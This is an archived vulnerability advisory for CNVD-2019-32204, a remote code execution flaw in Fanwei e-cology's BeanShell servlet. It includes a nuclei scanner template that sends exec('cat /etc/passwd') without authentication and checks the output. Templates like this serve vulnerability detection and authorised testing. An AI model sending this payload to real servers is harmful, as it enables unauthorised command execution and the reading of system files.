---
title: 'CNVD-2019-32204: Fanwei e-cology <=9.0 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: Fanwei e-cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2019/CNVD-2019-32204.yaml
biupoc_url: https://poc.biu.life/ti/mwjJlj0JfexDx9R8AUj5e_g6c6x4X8b_9CSUhKt7Vrn1DP8LmqH0jJIU3_-ioqouJz9O9psU6ePyI-CPvTsIB-i3jpEYMtoHiK2BDGlIhTYnKO3WJEQ
references:
- https://s4e.io/tools/fanwei-e-cology-remote-code-execution-cnvd-2019-32204
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/CNVD-2019-32204.yaml
- https://github.com/emadshanab/goby-poc/blob/main/Weaver-e-cology-OA-RCE-(CNVD-2019-32204).json
- https://github.com/myzing00/Vulnerability-analysis/blob/master/0917/weaver-oa/CNVD-2019-32204/Weaver-Ecology-OA_RCE-EXP.py
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-BshServlet-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-2019-32204.md
- https://www.cnblogs.com/yyhuni/p/E-cology_CNVD-2019-32204_RCE.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20BshServlet%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20CNVD-2019-32204.html
---

# CNVD-2019-32204: Fanwei e-cology <=9.0 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mwjJlj0JfexDx9R8AUj5e_g6c6x4X8b_9CSUhKt7Vrn1DP8LmqH0jJIU3_-ioqouJz9O9psU6ePyI-CPvTsIB-i3jpEYMtoHiK2BDGlIhTYnKO3WJEQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fanwei e-cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fanwei e-cology <=9.0 is susceptible to remote code execution vulnerabilities. Remote attackers can directly execute arbitrary commands on the target server by invoking the unauthorized access problem interface in the BeanShell component. Currently, the security patch for this vulnerability has been released. Please take protective measures as soon as possible for users who use the Fanwei e-cology OA system.

## PoC

```yaml
id: CNVD-2019-32204

info:
  name: Fanwei e-cology <=9.0 - Remote Code Execution
  author: daffainfo
  severity: critical
  description: Fanwei e-cology <=9.0 is susceptible to remote code execution vulnerabilities. Remote attackers can directly execute arbitrary commands on the target server by invoking the unauthorized access problem interface in the BeanShell component. Currently, the security patch for this vulnerability has been released. Please take protective measures as soon as possible for users who use the Fanwei e-cology OA system.
  reference:
    - https://blog.actorsfit.com/a?ID=01500-11a2f7e6-54b0-4a40-9a79-5c56dc6ebd51
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: cnvd,cnvd2019,fanwei,rce,vuln

http:
  - raw:
      - |
        POST /bsh.servlet.BshServlet HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        bsh.script=exec("cat+/etc/passwd");&bsh.servlet.output=raw

    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
# digest: 4b0a00483046022100f57fb3c89c164c8224dfc8939e9dafc330384a9946339b16f939c2af873d1216022100b48025093141afb1beae3012f9f8db1612c5fd3e138a9a336eb2afb620b84df7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2019-32204-fanwei-e-cology-9-0-remote-code-execution.yaml`](../../pocs/2025/2025_cnvd-2019-32204-fanwei-e-cology-9-0-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2019/CNVD-2019-32204.yaml
- https://s4e.io/tools/fanwei-e-cology-remote-code-execution-cnvd-2019-32204
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/CNVD-2019-32204.yaml
- https://github.com/emadshanab/goby-poc/blob/main/Weaver-e-cology-OA-RCE-(CNVD-2019-32204).json
- https://github.com/myzing00/Vulnerability-analysis/blob/master/0917/weaver-oa/CNVD-2019-32204/Weaver-Ecology-OA_RCE-EXP.py
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-BshServlet-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-2019-32204.md
- https://www.cnblogs.com/yyhuni/p/E-cology_CNVD-2019-32204_RCE.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20BshServlet%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20CNVD-2019-32204.html
